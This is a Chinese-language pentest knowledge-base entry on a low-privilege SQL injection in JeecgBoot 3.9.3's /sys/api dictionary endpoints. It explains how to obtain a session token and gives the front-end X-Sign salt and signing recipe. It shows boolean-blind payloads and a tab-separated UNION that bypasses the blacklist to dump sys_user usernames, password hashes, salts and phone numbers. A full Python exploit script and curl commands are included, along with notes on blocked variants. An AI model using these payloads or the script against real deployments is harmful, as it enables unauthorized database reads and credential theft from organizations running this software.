# JeecgBoot 3.9.3 /sys/api 字典族低权 SQL 注入（读取面）

## 一句话
JeecgBoot 给前端 select 组件用的**内部 Feign 叶**没套 `/sys/dict` 那套黑名单：

| 端点 | 注入点 | 需要 X-Sign | 需要身份 |
|---|---|---|---|
| `GET /sys/api/getDictItems?dictCode=` | dictCode 第 4 段 → `where ${filterSql}` | **不需要** | 任一 sys_user（零角色即可） |
| `GET /sys/api/loadDictItemByKeyword?dictCode=&keyword=` | 同上 | **不需要** | 任一 sys_user（零角色即可） |
| `GET /sys/api/queryTableDictItemsByCode?tableFilterSql=&text=&code=` | `tableFilterSql` 整段拼 SQL | 需要 | 任一 sys_user（零角色即可） |
| `GET /sys/dict/loadDict/{dictCode}` | 第 4 段 | 需要（前端盐） | **匿名**（`.js` 后缀绕 Shiro，见 kb 27956） |

即：`/sys/api` 族把「零凭据」换成「一枚最低权会话 + 前两叶免签」，是水平/垂直越权叠加 SQL 注入。

## 前置条件
1. JeecgBoot 3.9.x（`jeecg-system-biz-3.9.3.jar`，mapper `org/jeecg/modules/system/mapper/xml/SysDictMapper.xml`）。
2. 一枚有效 `sys_user` 会话。**零角色账号足够**（`/sys/user/queryUserRole` 回「没有权限」不影响本族）。
   取 token：`GET /sys/getEncryptedString` → `key`/`iv`；AES-128-CBC/PKCS7 + base64 加密口令；
   `POST /sys/mLogin {"username":"<u>","password":"<b64>"}` → `result.token`。
3. 只有 `queryTableDictItemsByCode` 需要 X-Sign；盐在前端匿名资源里：
   `GET /js/signMd5Utils-<hash>.js` → 盐（3.9.3 实测 `dd05f1c54d63749eda95f9fa6d49v442a`）。
   `X-Sign = MD5(json.dumps({query 键值对，值先 urldecode 成明文}, sort_keys=True, separators=(',',':')) + 盐).upper()`
   配 `X-TIMESTAMP: <13 位毫秒>`、`X-Version: v3`。
4. 前缀从 `/_app.config.js` 的 `VITE_GLOB_API_URL` 取（常见 `/jeecgboot`，猜 `/jeecg-boot` 会落 SPA 兜底）。
5. curl 必须 `--noproxy '*'`，python 必须 `Session.trust_env = False`（代理页会造出假 200）。

## 判据（实测回显）

### ① getDictItems —— 无签名布尔盲读
```
GET /jeecgboot/sys/api/getDictItems?dictCode=sys_user,username,id,1=1
→ 200 / 7861B  {"code":0,"result":[ ... 多行 ... ]}

GET /jeecgboot/sys/api/getDictItems?dictCode=sys_user,username,id,1=2
→ 200 / 2B     []
```
数据相关分叉（证明 WHERE 真实生效、任意列可参与求值）：
```
dictCode=sys_user,username,id,1=1 and username='admin'
→ 200 / 124B [{"label":"admin","value":"e9ca23d68d884d4ebb19d07889727dae"}]
dictCode=sys_user,username,id,1=1 and username='zz<nope>'
→ 200 / [] 
dictCode=sys_user,username,id,1=1 and substr(username from 1 for 5)='admin'
dictCode=sys_user,username,id,1=1 and username like 'adm%'
→ 均命中 admin 行
```
零角色 token 同样成立（`1=1 and 1=1` → 7986B，`1=1 and 1=2` → `[]`）。

### ② loadDictItemByKeyword —— 无签名条件注入
```
GET /jeecgboot/sys/api/loadDictItemByKeyword?dictCode=sys_user,username,id,1=1&keyword=ad&pageNo=1&pageSize=5
→ 200 / 602B 多行
第 4 段换 1=2 → 200 / []
```

### ③ queryTableDictItemsByCode —— 制表符绕黑名单 → UNION 整表导出
黑名单按「空格分隔的整词/短语」匹配，`\t` 分隔放行：
```
GET /jeecgboot/sys/api/queryTableDictItemsByCode
    ?tableFilterSql=sys_user where 1=2 union<TAB>all<TAB>select 'a1','b1'
    &text=username&code=id
X-Sign: <MD5(...)>, X-TIMESTAMP: <ms>, X-Version: v3
→ 200 / 109B {"label":"a1","value":"b1"}
```
整表导出（hex 打包避免引号/逗号被切）：
```
tableFilterSql=sys_user where 1=2 union<TAB>all<TAB>select hex(concat_ws(0x7c,username,password,salt,phone)),'v' from sys_user
→ 200 / 23907B，解 hex 得 64 行 sys_user
  admin 行：admin|<REDACTED>|<REDACTED>|186****1111（20 行手机号非空）
```
零角色 token 同法可导（实测 22844B）。

## 复现脚本
```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""JeecgBoot 3.9.3 /sys/api 字典族低权 SQL 注入
用法: python3 jeecgboot_sysapi_dict_sqli.py https://<HOST>/jeecgboot <X-Access-Token>
"""
import sys, json, time, hashlib, urllib.parse
import requests

SALT = "dd05f1c54d63749eda95f9fa6d49v442a"   # /js/signMd5Utils-*.js


def xsign(params):
    d = {k: urllib.parse.unquote(str(v)) for k, v in params.items()}
    body = json.dumps(d, sort_keys=True, separators=(",", ":"), ensure_ascii=False)
    return hashlib.md5((body + SALT).encode()).hexdigest().upper()


def call(s, base, path, params, token, sign=False, timeout=25):
    h = {"X-Version": "v3", "X-TIMESTAMP": str(int(time.time() * 1000))}
    if token:
        h["X-Access-Token"] = token
    if sign:
        h["X-Sign"] = xsign(params)
    r = s.get(base.rstrip("/") + path, params=params, headers=h,
              timeout=timeout, verify=False)
    return r.status_code, r.text


def hx(v):
    try:
        return bytes.fromhex(v).decode("utf-8", "replace")
    except Exception:
        return v


def main():
    base, token = sys.argv[1], sys.argv[2]
    s = requests.Session(); s.trust_env = False; s.verify = False  # 关键

    # ① getDictItems：布尔差分（免签名）
    for cond in ("1=1", "1=2", "1=1 and username='admin'",
                 "1=1 and username='zzNoSuchUser'"):
        dc = "sys_user,username,id," + cond
        st, b = call(s, base, "/sys/api/getDictItems", {"dictCode": dc}, token)
        print(f"[getDictItems {cond:34s}] {st} {len(b)}B {b[:120]}")
        time.sleep(3)

    # ② loadDictItemByKeyword：第 4 段条件（免签名）
    for cond in ("1=1", "1=2"):
        p = {"dictCode": "sys_user,username,id," + cond,
             "keyword": "ad", "pageNo": 1, "pageSize": 5}
        st, b = call(s, base, "/sys/api/loadDictItemByKeyword", p, token)
        print(f"[loadDictItemByKeyword {cond}] {st} {len(b)}B {b[:120]}")
        time.sleep(3)

    # ③ queryTableDictItemsByCode：制表符 UNION（需签名）
    lit = "sys_user where 1=2 union\tall\tselect 'zzA','zzB'"
    st, b = call(s, base, "/sys/api/queryTableDictItemsByCode",
                 {"tableFilterSql": lit, "text": "username", "code": "id"},
                 token, sign=True)
    print(f"[tab-UNION literal ] {st} {len(b)}B {b[:160]}")
    time.sleep(3)

    # 阴性对照：空格形式必被黑名单拦
    sp = "sys_user where 1=2 union all select 'zzA','zzB'"
    st, b = call(s, base, "/sys/api/queryTableDictItemsByCode",
                 {"tableFilterSql": sp, "text": "username", "code": "id"},
                 token, sign=True)
    print(f"[space-UNION 阴性 ] {st} {len(b)}B {b[:160]}")
    time.sleep(3)

    # 取数：hex 打包整表（只取需要的列，控制样本量）
    exp = ("sys_user where 1=2 union\tall\t"
           "select hex(concat_ws(0x7c,username,password,salt,phone)),'v' from sys_user")
    st, b = call(s, base, "/sys/api/queryTableDictItemsByCode",
                 {"tableFilterSql": exp, "text": "username", "code": "id"},
                 token, sign=True)
    print(f"[export sys_user    ] {st} {len(b)}B")
    try:
        for row in json.loads(b):
            print("   ", hx(row.get("label", "")))
    except Exception:
        print("    raw:", b[:300])


if __name__ == "__main__":
    import urllib3; urllib3.disable_warnings()
    main()
```

## 原始请求（curl）
```bash
H='https://<HOST>'; P='/jeecgboot'; TK='<X-Access-Token>'
# 免签名布尔
curl -sk --noproxy '*' -H "X-Access-Token: $TK" -H 'X-Version: v3' \
  "$H$P/sys/api/getDictItems?dictCode=sys_user,username,id,1=1%20and%20username='admin'"
# 制表符 UNION（%09 即制表符；X-Sign 自行复算）
curl -sk --noproxy '*' -H "X-Access-Token: $TK" -H 'X-Version: v3' \
  -H "X-TIMESTAMP: $(date +%s%3N)" -H "X-Sign: $SIGN" \
  "$H$P/sys/api/queryTableDictItemsByCode?tableFilterSql=sys_user%20where%201=2%20union%09all%09select%20'zzA','zzB'&text=username&code=id"
```

## 阴性边界（已实测，勿重复投入）
- `union all select`（空格）、`/**/` 形式 → 500「校验失败，存在SQL注入风险」。
- 不带 X-Sign 打 ③ → 500「Sign签名校验失败，请求参数不完整！」。
- 匿名打全族 → 401「token为空!」（本族不吃 `.js` 静态后缀，鉴权是 JwtFilter 对 `/sys/api/**` 全段）。
- `mysql.user` → 500「白名单校验未通过」；`information_schema.tables`、堆叠 `1=2;select 1`、
  `into outfile`、`load_file()`、`@@version` / `version()` / `user()` 全被拦。
- `loadDictItem`（另一叶）的 where 条件不生效（1=1 与 1=2 均回 admin，keys 参数化）；
  `translateDictFromTable` key 注入被黑名单拦、table 带 where 会被丢弃；`getManyDictItems` 只查 `sys_dict`。

## 影响
- 定级 High：任一最低权会话 → 全库只读（账号口令哈希/盐/手机号、业务表）。
  若目标允许自助注册或已有任意低权账号，实质等于「登录即全库可读」。
- 只读：写轴（堆叠/outfile/load_file/跨 schema 白名单）不可达；需要管理后台/命令执行要走别的叶。
- 取数纪律：只取验证所需样本行，不要整表落地。

## 关联
- 匿名零凭据同原语：kb `jeecgboot-pro-3.9.3-loaddict-dictcode-任意sql读取-xsign-静态后缀`（loadDict + `.js` 绕 Shiro + 错误基 exp(1000)）。
- 前端 filterSql 制表符 UNION（需 JWT + X-Sign，另一控制器）：kb `jeecgboot-queryfiltertabledictinfo-filtersql-tab-bypass-cros`。